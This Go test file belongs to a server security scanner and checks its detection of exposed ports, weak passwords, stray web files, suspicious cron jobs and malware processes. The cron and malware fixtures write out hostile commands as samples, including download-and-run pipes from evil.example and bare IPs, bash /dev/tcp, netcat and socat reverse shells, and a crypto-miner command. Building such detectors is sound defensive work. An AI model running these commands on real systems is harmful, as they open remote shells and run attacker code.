package servershield

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

const dscanTestSsOutput = `Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port Process
tcp   LISTEN 0      128    0.0.0.0:6379       0.0.0.0:*         users:(("redis-server",pid=101,fd=6))
tcp   LISTEN 0      128    127.0.0.1:3306     0.0.0.0:*         users:(("mysqld",pid=102,fd=21))
tcp   LISTEN 0      128    0.0.0.0:5432       0.0.0.0:*         users:(("postgres",pid=103,fd=5))
tcp   LISTEN 0      511    [::]:9200          [::]:*            users:(("java",pid=104,fd=42))
tcp   LISTEN 0      511    0.0.0.0:80         0.0.0.0:*         users:(("nginx",pid=105,fd=6))
tcp   LISTEN 0      511    *:2375             *:*               users:(("dockerd",pid=106,fd=12))
tcp   LISTEN 0      511    0.0.0.0:21         0.0.0.0:*         users:(("vsftpd",pid=107,fd=3))
tcp   LISTEN 0      511    0.0.0.0:3389       0.0.0.0:*         users:(("xrdp",pid=108,fd=3))
tcp   LISTEN 0      511    0.0.0.0:23         0.0.0.0:*         users:(("telnetd",pid=109,fd=3))
udp   UNCONN 0      0      127.0.0.1:68       0.0.0.0:*         users:(("dhclient",pid=110,fd=4))
tcp   LISTEN 0      511    127.0.0.1:11211    0.0.0.0:*         users:(("memcached",pid=111,fd=5))
tcp   LISTEN 0      511    0.0.0.0:27017      0.0.0.0:*         users:(("mongod",pid=112,fd=3))
tcp   LISTEN 0      511    [::1]:6379         [::]:*            users:(("redis-server",pid=101,fd=7))
`

func TestS04ParseSsListenText(t *testing.T) {
	entries := parseSsListenText(dscanTestSsOutput)
	if len(entries) < 10 {
		t.Fatalf("expected >=10 parsed entries, got %d: %+v", len(entries), entries)
	}
	var foundRedis, foundMySQL, foundV6 bool
	for _, e := range entries {
		switch {
		case e.Port == 6379 && e.Addr == "0.0.0.0" && e.Proto == "tcp":
			foundRedis = true
			if e.Process != "redis-server" {
				t.Errorf("redis process = %q", e.Process)
			}
		case e.Port == 3306 && e.Addr == "127.0.0.1":
			foundMySQL = true
		case e.Port == 9200 && e.Addr == "::":
			foundV6 = true
		}
	}
	if !foundRedis || !foundMySQL || !foundV6 {
		t.Errorf("parsed entries incomplete: redis=%v mysql=%v v6=%v (%+v)", foundRedis, foundMySQL, foundV6, entries)
	}
	// Header/garbage lines are ignored.
	if got := parseSsListenText("Netid State Recv-Q\n\nfoo bar\n"); len(got) != 0 {
		t.Errorf("expected no entries from garbage, got %+v", got)
	}
}

func TestS04DetectExposure(t *testing.T) {
	root := t.TempDir()
	hwTestWrite(t, root, "proc/sys/net/ipv4/ip_forward", "1\n", 0o644)
	hwTestWrite(t, root, "var/run/docker.sock", "", 0o660)

	findings := detectExposure(root, nil, dscanTestSsOutput)
	byTitle := map[string]Finding{}
	ports := map[int]Finding{}
	for _, f := range findings {
		if f.Type != "exposure" {
			t.Errorf("unexpected type %q", f.Type)
		}
		if !f.Dismissible {
			t.Errorf("finding %s should be dismissible", f.ID)
		}
		if strings.Contains(f.Title, "服务（") {
			byTitle[f.Title] = f
		}
		for _, p := range []int{6379, 5432, 9200, 2375, 21, 3389, 23, 27017} {
			if strings.Contains(f.Title, "（"+dscanItoa(p)+"）") {
				ports[p] = f
			}
		}
	}
	// Wildcard-bound risky ports flagged.
	for _, p := range []int{6379, 5432, 9200, 2375, 3389, 27017} {
		f, ok := ports[p]
		if !ok {
			t.Errorf("port %d should be flagged", p)
			continue
		}
		if f.Severity != "high" {
			t.Errorf("port %d severity = %q, want high", p, f.Severity)
		}
	}
	// Loopback-only and non-risky ports not flagged.
	for _, p := range []int{3306, 80, 11211} {
		if f, ok := ports[p]; ok {
			t.Errorf("port %d should not be flagged (loopback/safe), got %+v", p, f)
		}
	}
	for _, p := range []int{21, 23} {
		if f := ports[p]; f.Severity != "medium" {
			t.Errorf("port %d severity = %q, want medium", p, f.Severity)
		}
	}
	// Deduplicated per proto+port (redis appears twice: 0.0.0.0 and [::1]).
	count6379 := 0
	for _, f := range findings {
		if strings.Contains(f.Title, "（6379）") {
			count6379++
		}
	}
	if count6379 != 1 {
		t.Errorf("expected exactly 1 redis finding, got %d", count6379)
	}
	// IP forwarding info finding.
	var hasForward, hasDocker bool
	for _, f := range findings {
		if strings.Contains(f.Title, "IP 转发") {
			hasForward = true
			if f.Severity != "info" && f.Severity != "medium" {
				t.Errorf("ip_forward severity = %q", f.Severity)
			}
		}
		if strings.Contains(f.Title, "Docker Socket") {
			hasDocker = true
			if f.Severity != "info" {
				t.Errorf("docker.sock severity = %q", f.Severity)
			}
		}
	}
	if !hasForward {
		t.Errorf("expected IP forwarding finding")
	}
	if !hasDocker {
		t.Errorf("expected docker socket finding")
	}
	// No docker.sock / ip_forward -> no such findings.
	findings2 := detectExposure(t.TempDir(), map[string]string{"net.ipv4.ip_forward": "0"}, "")
	if len(findings2) != 0 {
		t.Errorf("expected no exposure findings for clean host, got %+v", findings2)
	}
}

func dscanItoa(n int) string {
	if n == 0 {
		return "0"
	}
	neg := n < 0
	if neg {
		n = -n
	}
	var b []byte
	for n > 0 {
		b = append([]byte{byte('0' + n%10)}, b...)
		n /= 10
	}
	if neg {
		b = append([]byte{'-'}, b...)
	}
	return string(b)
}

func TestS04DetectWeakPasswords(t *testing.T) {
	root := t.TempDir()
	hwTestWrite(t, root, "etc/passwd", strings.Join([]string{
		"root:x:0:0:root:/root:/bin/bash",
		"alice:x:1000:1000::/home/alice:/bin/bash",
		"svc:x:999:999::/srv:/usr/sbin/nologin",
		"",
	}, "\n"), 0o644)
	hwTestWrite(t, root, "etc/shadow", strings.Join([]string{
		"root:$6$salt$hash:19000:0:99999:7:::",
		"alice::19000:0:99999:7:::",
		"svc::19000:0:99999:7:::",
		"",
	}, "\n"), 0o640)
	hwTestWrite(t, root, "etc/ssh/sshd_config", "PermitRootLogin yes\nPasswordAuthentication yes\n", 0o644)
	hwTestWrite(t, root, "var/www/html/wp-config.php", strings.Join([]string{
		"<?php",
		"define( 'DB_NAME', 'wordpress' );",
		"define( 'DB_PASSWORD', 'Sup3rS3cretValue!' );",
		"$password = 'another-secret-123';",
		"// password: 'commentedout'",
		"",
	}, "\n"), 0o644)
	hwTestWrite(t, root, "opt/app/.env", "DB_PASSWORD=hunter2hunter2\nDB_HOST=localhost\nSECRET_KEY='topsecretvalue'\nAPP_PASSWORD=changeme\n", 0o600)
	hwTestWrite(t, root, "opt/app/config.php", "<?php $cfg = ['password' => 'short', 'passwd' => 'LongEnoughPass'];", 0o644)
	hwTestWrite(t, root, "var/www/html/index.php", "<?php echo 'DB_PASSWORD=notscanned';", 0o644)

	findings := detectWeakPasswords(root)
	var emptyAlice, rootLogin, sshPass bool
	var plaintext []Finding
	for _, f := range findings {
		if f.Type != "weak-password" {
			t.Errorf("unexpected type %q", f.Type)
		}
		if strings.Contains(f.Title, "alice 为空密码") {
			emptyAlice = true
			if f.Severity != "high" {
				t.Errorf("empty password severity = %q", f.Severity)
			}
		}
		if strings.Contains(f.Title, "root 使用密码登录") {
			rootLogin = true
		}
		if strings.Contains(f.Title, "SSH 密码认证已开启") {
			sshPass = true
		}
		if strings.Contains(f.Title, "明文密码") {
			plaintext = append(plaintext, f)
		}
	}
	if !emptyAlice {
		t.Errorf("expected empty password finding for alice")
	}
	if !rootLogin || !sshPass {
		t.Errorf("expected root login (%v) and ssh password auth (%v) findings", rootLogin, sshPass)
	}
	for _, f := range findings {
		if strings.Contains(f.Title, "svc") {
			t.Errorf("non-loginable svc should not be reported: %+v", f)
		}
	}
	if len(plaintext) < 5 {
		t.Errorf("expected >=5 plaintext findings, got %d: %+v", len(plaintext), plaintext)
	}
	// Masking: actual secret values must never appear anywhere in findings.
	secrets := []string{"Sup3rS3cretValue!", "another-secret-123", "hunter2hunter2", "topsecretvalue", "LongEnoughPass"}
	for _, f := range findings {
		blob := f.Title + " " + f.Detail + " " + f.Evidence + " " + f.Fix + " " + f.Path
		for _, sec := range secrets {
			if strings.Contains(blob, sec) {
				t.Errorf("finding leaked secret value %q: %+v", sec, f)
			}
		}
	}
	// Placeholder / short values skipped, evidence has line number + key + ***.
	var sawDBPw, sawEnvKey, sawPasswdKey bool
	for _, f := range plaintext {
		if strings.Contains(f.Evidence, "wp-config.php:3 DB_PASSWORD = ***") {
			sawDBPw = true
		}
		if strings.Contains(f.Evidence, ".env:1 DB_PASSWORD = ***") {
			sawEnvKey = true
		}
		if strings.Contains(f.Evidence, "config.php:1 passwd = ***") {
			sawPasswdKey = true
		}
		if strings.Contains(f.Evidence, "changeme") || strings.Contains(f.Evidence, "commentedout") {
			t.Errorf("placeholder/comment value flagged: %+v", f)
		}
	}
	if !sawDBPw || !sawEnvKey || !sawPasswdKey {
		t.Errorf("missing expected masked evidence: db=%v env=%v passwd=%v (%+v)", sawDBPw, sawEnvKey, sawPasswdKey, plaintext)
	}

	// Safe ssh config -> no ssh findings.
	root2 := t.TempDir()
	hwTestWrite(t, root2, "etc/ssh/sshd_config", "PermitRootLogin prohibit-password\nPasswordAuthentication no\n", 0o644)
	for _, f := range detectWeakPasswords(root2) {
		t.Errorf("clean host should yield no findings, got %+v", f)
	}
}

func TestS04DetectWebFiles(t *testing.T) {
	root := t.TempDir()
	hwTestWrite(t, root, "var/www/html/index.html", "<h1>hi</h1>", 0o644)
	hwTestWrite(t, root, "var/www/html/.git/HEAD", "ref: refs/heads/main\n", 0o644)
	hwTestWrite(t, root, "var/www/html/.env", "DB_PASS=x\n", 0o600)
	hwTestWrite(t, root, "var/www/html/wp-config.php.bak", "<?php", 0o644)
	hwTestWrite(t, root, "var/www/html/phpinfo.php", "<?php phpinfo();", 0o644)
	hwTestWrite(t, root, "var/www/html/backup.zip", "PK", 0o644)
	hwTestWrite(t, root, "var/www/html/dump.sql", "select 1;", 0o644)
	hwTestWrite(t, root, "var/www/html/extra.sql", "select 2;", 0o644)
	hwTestWrite(t, root, "usr/share/nginx/html/.svn/entries", "10\n", 0o644)
	hwTestWrite(t, root, "etc/nginx/conf.d/site.conf", strings.Join([]string{
		"server {",
		"    listen 80;",
		"    autoindex on;",
		"    # autoindex on;",
		"    location /files { autoindex off; }",
		"}",
		"",
	}, "\n"), 0o644)
	hwTestWrite(t, root, "etc/nginx/sites-enabled/other", "server {\n  autoindex on;\n}\n", 0o644)

	findings := detectWebFiles(root, "")
	byPath := map[string]Finding{}
	autoindexCount := 0
	for _, f := range findings {
		if f.Type != "web-files" {
			t.Errorf("unexpected type %q", f.Type)
		}
		if strings.Contains(f.Title, "autoindex") {
			autoindexCount++
			if !strings.Contains(f.Evidence, "site.conf:3") && !strings.Contains(f.Evidence, "other:2") {
				t.Errorf("unexpected autoindex evidence: %+v", f)
			}
			if strings.Contains(f.Evidence, "# autoindex") || strings.Contains(f.Evidence, "autoindex off") {
				t.Errorf("commented/off autoindex should be ignored: %+v", f)
			}
			continue
		}
		byPath[f.Path] = f
	}
	for _, p := range []string{
		"/var/www/html/.git/HEAD", "/var/www/html/.env", "/var/www/html/wp-config.php.bak",
		"/var/www/html/phpinfo.php", "/var/www/html/backup.zip", "/var/www/html/dump.sql",
		"/var/www/html/extra.sql", "/usr/share/nginx/html/.svn/entries",
	} {
		if _, ok := byPath[p]; !ok {
			t.Errorf("missing sensitive file finding for %s", p)
		}
	}
	if len(byPath) != 8 {
		t.Errorf("expected 8 sensitive file findings, got %d: %+v", len(byPath), byPath)
	}
	if autoindexCount != 2 {
		t.Errorf("expected 2 autoindex findings, got %d", autoindexCount)
	}
	if byPath["/var/www/html/.git/HEAD"].Severity != "high" {
		t.Errorf(".git/HEAD should be high")
	}
	if byPath["/var/www/html/.env"].Severity != "high" {
		t.Errorf(".env should be high")
	}

	// ss_settings["sites"] overrides default roots.
	root2 := t.TempDir()
	hwTestWrite(t, root2, "srv/shop/public/.env", "SECRET=1\n", 0o600)
	hwTestWrite(t, root2, "srv/shop/public/index.php", "<?php", 0o644)
	hwTestWrite(t, root2, "var/www/html/.env", "SHOULD_NOT_BE_SCANNED=1\n", 0o600)
	sitesJSON := `[{"id":"s1","name":"shop","root":"/srv/shop/public"}]`
	f2 := detectWebFiles(root2, sitesJSON)
	if len(f2) != 1 || f2[0].Path != "/srv/shop/public/.env" {
		t.Errorf("sites override wrong: %+v", f2)
	}
	// Clean root -> no findings.
	if got := detectWebFiles(t.TempDir(), ""); len(got) != 0 {
		t.Errorf("clean root should yield no findings: %+v", got)
	}
}

func TestS04BaselineFindings(t *testing.T) {
	checks := []HardeningCheck{
		{ID: "ssh-root-login", Category: "ssh", Title: "禁止 root 密码登录", Desc: "d", Risk: "high", Current: "PermitRootLogin yes", Expected: "no", Status: "failed", AutoFix: true},
		{ID: "ssh-port", Category: "ssh", Title: "SSH 默认端口", Desc: "d", Risk: "low", Current: "Port 22", Expected: "!=22", Status: "failed", AutoFix: false},
		{ID: "kernel.dmesg_restrict", Category: "sysctl", Title: "限制 dmesg 访问", Desc: "d", Risk: "medium", Current: "1", Expected: "1", Status: "passed", AutoFix: true},
		{ID: "shadow-perm", Category: "perms", Title: "x", Desc: "d", Risk: "weird", Current: "c", Expected: "e", Status: "failed"},
	}
	fs := baselineFindings(checks)
	if len(fs) != 3 {
		t.Fatalf("expected 3 baseline findings, got %d", len(fs))
	}
	sev := map[string]string{}
	for _, f := range fs {
		if f.Type != "baseline" {
			t.Errorf("type = %q", f.Type)
		}
		sev[f.Title] = f.Severity
	}
	if sev["基线未通过：禁止 root 密码登录"] != "high" {
		t.Errorf("high risk mapping wrong: %+v", sev)
	}
	if sev["基线未通过：SSH 默认端口"] != "low" {
		t.Errorf("low risk mapping wrong: %+v", sev)
	}
	if sev["基线未通过：x"] != "medium" {
		t.Errorf("invalid risk should default to medium: %+v", sev)
	}
}

func TestS04DetectCron(t *testing.T) {
	root := t.TempDir()
	hwTestWrite(t, root, "etc/crontab", strings.Join([]string{
		"SHELL=/bin/sh",
		"17 * * * * root cd / && run-parts --report /etc/cron.hourly",
		"* * * * * root curl -fsSL http://evil.example/x.sh | bash",
		"",
	}, "\n"), 0o644)
	hwTestWrite(t, root, "etc/cron.d/backup", strings.Join([]string{
		"# normal job",
		"0 3 * * * root /usr/local/bin/backup.sh",
		"*/5 * * * * root wget -qO- http://45.33.32.156/p | sh",
		"*/10 * * * * root echo dGVzdA== | base64 -d | sh",
		"",
	}, "\n"), 0o644)
	hwTestWrite(t, root, "var/spool/cron/crontabs/root", strings.Join([]string{
		"@reboot bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
		"* * * * * nc -e /bin/sh 1.2.3.4 4444",
		"",
	}, "\n"), 0o600)
	hwTestWrite(t, root, "var/spool/cron/www", "@daily socat exec:'bash -li',pty,stderr tcp:1.2.3.4:4444\n", 0o600)
	hwTestWrite(t, root, "var/spool/cron/crontabs/README", "# curl http://x | sh\n", 0o600) // comment only

	crontabOut := "MAILTO=\"\"\n@hourly curl http://bit.ly/abc | bash\n"
	findings := detectCron(root, crontabOut)
	labels := map[string]int{}
	for _, f := range findings {
		if f.Type != "cron" {
			t.Errorf("unexpected type %q", f.Type)
		}
		switch f.Severity {
		case "high", "medium", "low", "info":
		default:
			t.Errorf("bad severity %q", f.Severity)
		}
		for _, key := range []string{"管道", "base64", "/dev/tcp", "nc -e", "socat", "裸 IP"} {
			if strings.Contains(f.Title, key) {
				labels[key]++
			}
		}
	}
	for _, key := range []string{"管道", "base64", "/dev/tcp", "nc -e", "socat", "裸 IP"} {
		if labels[key] == 0 {
			t.Errorf("expected cron finding matching %q, got %+v", key, findings)
		}
	}
	if len(findings) != 7 {
		t.Errorf("expected 7 suspicious cron findings, got %d: %+v", len(findings), findings)
	}
	for _, f := range findings {
		if strings.Contains(f.Evidence, "run-parts") || strings.Contains(f.Evidence, "backup.sh") {
			t.Errorf("legit cron line flagged: %+v", f)
		}
		if strings.Contains(f.Evidence, "README") {
			t.Errorf("comment-only file flagged: %+v", f)
		}
	}
	// Clean cron -> nothing.
	root2 := t.TempDir()
	hwTestWrite(t, root2, "etc/crontab", "0 4 * * * root /usr/bin/apt-get update\n", 0o644)
	if got := detectCron(root2, ""); len(got) != 0 {
		t.Errorf("clean cron yielded findings: %+v", got)
	}
}

func TestS04DetectMalware(t *testing.T) {
	root := t.TempDir()
	psOut := strings.Join([]string{
		"  PID USER     COMMAND",
		"    1 root     /sbin/init",
		"  812 root     /usr/bin/xmrig -o pool.minexmr.com:4444 --donate-level 1",
		"  901 www-data bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
		"  902 nobody   nc -e /bin/sh 5.6.7.8 9001",
		"  903 root     socat exec:'bash -li',pty tcp:5.6.7.8:9002",
		"  904 root     python3 -c 'import socket,os;s=socket.socket();s.connect((\"1.1.1.1\",443))'",
		"  905 root     perl -e 'use IO::Socket::INET; socket(S,PF_INET,SOCK_STREAM,0)'",
		"  906 root     kdevtmpfsi --worker stratum+tcp://pool:3333",
		"  907 root     /usr/sbin/nginx -g daemon off;",
		"  908 root     python3 /opt/app/worker.py --socket-mode tcp",
		"",
	}, "\n")
	hwTestWrite(t, root, "tmp/exploit", "#!/bin/sh\n", 0o755)
	// Use Chtimes to set a deterministic mtime.
	old := time.Date(2026, 1, 2, 3, 4, 5, 0, time.UTC)
	_ = os.Chtimes(filepath.Join(root, "tmp", "exploit"), old, old)
	hwTestWrite(t, root, "tmp/notes.txt", "hello", 0o644)
	hwTestWrite(t, root, "tmp/empty-exec", "", 0o755)
	hwTestWrite(t, root, "var/tmp/.x", "ELF", 0o700)
	hwTestWrite(t, root, "dev/shm/payload", "ELF", 0o755)
	hwTestWrite(t, root, "etc/ld.so.preload", "/usr/lib/libevil.so\n", 0o644)

	findings := detectMalware(root, psOut)
	procCount, tmpCount := 0, 0
	var hasPreload bool
	for _, f := range findings {
		if f.Type != "malware" {
			t.Errorf("unexpected type %q", f.Type)
		}
		switch {
		case strings.Contains(f.Title, "可疑进程"):
			procCount++
			if f.Severity != "high" {
				t.Errorf("process finding should be high: %+v", f)
			}
			if strings.Contains(f.Evidence, "nginx") || strings.Contains(f.Evidence, "worker.py") || strings.Contains(f.Evidence, "/sbin/init") {
				t.Errorf("benign process flagged: %+v", f)
			}
		case strings.Contains(f.Title, "临时目录存在可执行文件"):
			tmpCount++
			if f.Severity != "medium" {
				t.Errorf("temp exec finding should be medium: %+v", f)
			}
			if strings.Contains(f.Path, "notes.txt") || strings.Contains(f.Path, "empty-exec") {
				t.Errorf("non-exec/empty file flagged: %+v", f)
			}
		case strings.Contains(f.Title, "ld.so.preload"):
			hasPreload = true
			if f.Severity != "high" {
				t.Errorf("ld.so.preload should be high")
			}
		}
	}
	if procCount != 7 {
		t.Errorf("expected 7 suspicious processes, got %d: %+v", procCount, findings)
	}
	if tmpCount != 3 {
		t.Errorf("expected 3 temp executables (tmp, var/tmp, dev/shm), got %d: %+v", tmpCount, findings)
	}
	if !hasPreload {
		t.Errorf("expected ld.so.preload finding")
	}
	for _, f := range findings {
		if strings.HasPrefix(f.Path, "/tmp/exploit") && !strings.Contains(f.Evidence, "大小 10 字节") {
			t.Errorf("tmp exploit evidence missing size: %q", f.Evidence)
		}
		if strings.HasPrefix(f.Path, "/tmp/exploit") && !strings.Contains(f.Evidence, "2026-01-02T03:04:05Z") {
			t.Errorf("tmp exploit evidence missing mtime: %q", f.Evidence)
		}
	}
	// Clean ps -> no proc findings.
	clean := detectMalware(t.TempDir(), "  PID USER COMMAND\n    1 root /sbin/init\n")
	if len(clean) != 0 {
		t.Errorf("clean host should yield nothing, got %+v", clean)
	}
}

func TestS04DetectScoreAndSummary(t *testing.T) {
	cases := []struct {
		high, medium, low, info int
		score, total            int
	}{
		{0, 0, 0, 0, 100, 0},
		{1, 0, 0, 0, 80, 1},
		{0, 2, 0, 1, 80, 3},
		{0, 0, 5, 0, 85, 5},
		{1, 1, 1, 0, 67, 3},
		{3, 2, 1, 0, 17, 6},
		{5, 1, 0, 0, 0, 6},
		{6, 0, 0, 0, 0, 6},
	}
	for _, c := range cases {
		var fs []Finding
		for i := 0; i < c.high; i++ {
			fs = append(fs, Finding{ID: "h" + dscanItoa(i), Type: "x", Severity: "high"})
		}
		for i := 0; i < c.medium; i++ {
			fs = append(fs, Finding{ID: "m" + dscanItoa(i), Type: "x", Severity: "medium"})
		}
		for i := 0; i < c.low; i++ {
			fs = append(fs, Finding{ID: "l" + dscanItoa(i), Type: "x", Severity: "low"})
		}
		for i := 0; i < c.info; i++ {
			fs = append(fs, Finding{ID: "i" + dscanItoa(i), Type: "x", Severity: "info"})
		}
		s := computeDetectSummary(fs)
		if s.Score != c.score || s.Total != c.total || s.High != c.high || s.Medium != c.medium || s.Low != c.low || s.Info != c.info {
			t.Errorf("summary(%+v) = %+v, want score=%d total=%d", c, s, c.score, c.total)
		}
	}
	if detectScore(-5, -5, -5) != 100 {
		t.Errorf("score must clamp to 100")
	}
	if detectScore(10, 10, 10) != 0 {
		t.Errorf("score must clamp to 0")
	}
}

func TestS04FindingIDStabilityAndSorting(t *testing.T) {
	a := dscanFindingID("exposure", "port", "tcp", "6379")
	b := dscanFindingID("exposure", "port", "tcp", "6379")
	c := dscanFindingID("exposure", "port", "tcp", "3306")
	if a != b {
		t.Errorf("finding ID not stable: %q vs %q", a, b)
	}
	if a == c {
		t.Errorf("different findings share ID: %q", a)
	}
	if !strings.HasPrefix(a, "exposure-") {
		t.Errorf("finding ID prefix wrong: %q", a)
	}
	if len(a) != len("exposure-")+8 {
		t.Errorf("finding ID shape unexpected: %q", a)
	}
	// Same finding across repeated runs produces identical IDs.
	root := hwTestFixture(t)
	run1 := runDetectChecks([]string{"weak-password", "baseline"}, detectInput{root: root, hardening: evalHardeningChecks(hwEnv{root: root, goos: "linux"})})
	run2 := runDetectChecks([]string{"weak-password", "baseline"}, detectInput{root: root, hardening: evalHardeningChecks(hwEnv{root: root, goos: "linux"})})
	if len(run1) == 0 || len(run1) != len(run2) {
		t.Fatalf("expected stable non-empty findings, got %d vs %d", len(run1), len(run2))
	}
	for i := range run1 {
		if run1[i].ID != run2[i].ID {
			t.Errorf("finding ID changed between runs at %d: %s vs %s", i, run1[i].ID, run2[i].ID)
		}
	}
	// Sorting: high before medium before low before info.
	mixed := []Finding{
		{ID: "1", Severity: "info"}, {ID: "2", Severity: "low"}, {ID: "3", Severity: "high"},
		{ID: "4", Severity: "medium"}, {ID: "5", Severity: "high"}, {ID: "6", Severity: "low"},
	}
	sortFindings(mixed)
	wantOrder := []string{"high", "high", "medium", "low", "low", "info"}
	for i, w := range wantOrder {
		if mixed[i].Severity != w {
			t.Errorf("sort position %d = %s, want %s", i, mixed[i].Severity, w)
		}
	}
}

func TestS04DetectFilterDismissed(t *testing.T) {
	all := []Finding{
		{ID: "a", Severity: "high"},
		{ID: "b", Severity: "medium"},
		{ID: "c", Severity: "low"},
	}
	vis, n := detectFilterDismissed(all, map[string]bool{"b": true})
	if n != 1 || len(vis) != 2 || vis[0].ID != "a" || vis[1].ID != "c" {
		t.Errorf("filter wrong: vis=%+v n=%d", vis, n)
	}
	s := computeDetectSummary(vis)
	s.Dismissed = n
	if s.High != 1 || s.Low != 1 || s.Medium != 0 || s.Total != 2 || s.Dismissed != 1 || s.Score != 77 {
		t.Errorf("summary after dismissal wrong: %+v", s)
	}
	vis2, n2 := detectFilterDismissed(all, nil)
	if n2 != 0 || len(vis2) != 3 {
		t.Errorf("nil dismissed wrong")
	}
}

func TestS04DetectNormalizeTypes(t *testing.T) {
	got, err := detectNormalizeTypes(nil)
	if err != nil || len(got) != 6 {
		t.Fatalf("default types wrong: %v %v", got, err)
	}
	got2, err := detectNormalizeTypes([]string{"web-files", "Cron", "web-files", " "})
	if err != nil || len(got2) != 2 || got2[0] != "web-files" || got2[1] != "cron" {
		t.Errorf("normalize wrong: %v %v", got2, err)
	}
	if _, err := detectNormalizeTypes([]string{"bogus"}); err == nil {
		t.Errorf("expected error for unknown type")
	}
}

func TestS04RunDetectChecksCombined(t *testing.T) {
	root := hwTestFixture(t)
	hwTestWrite(t, root, "tmp/run-me", "x", 0o755)
	hwTestWrite(t, root, "etc/cron.d/evil", "* * * * * root bash -i >& /dev/tcp/9.9.9.9/4444 0>&1\n", 0o644)
	hwTestWrite(t, root, "var/www/html/.git/HEAD", "ref: refs/heads/main\n", 0o644)
	in := detectInput{
		root:          root,
		ssOutput:      dscanTestSsOutput,
		psOutput:      "PID USER COMMAND\n 10 root xmrig --donate-level 1\n",
		crontabOutput: "",
		hardening:     evalHardeningChecks(hwEnv{root: root, goos: "linux"}),
	}
	fs := runDetectChecks(detectAllTypes(), in)
	types := map[string]int{}
	for _, f := range fs {
		types[f.Type]++
	}
	for _, typ := range detectAllTypes() {
		if types[typ] == 0 {
			t.Errorf("expected at least one %s finding, got types=%v", typ, types)
		}
	}
	for i := 1; i < len(fs); i++ {
		if detectSeverityRank(fs[i-1].Severity) > detectSeverityRank(fs[i].Severity) {
			t.Errorf("findings not sorted at %d", i)
		}
	}
	if fs[len(fs)-1].Severity != "info" && types["info"] > 0 {
		t.Errorf("info findings should sort last")
	}
}
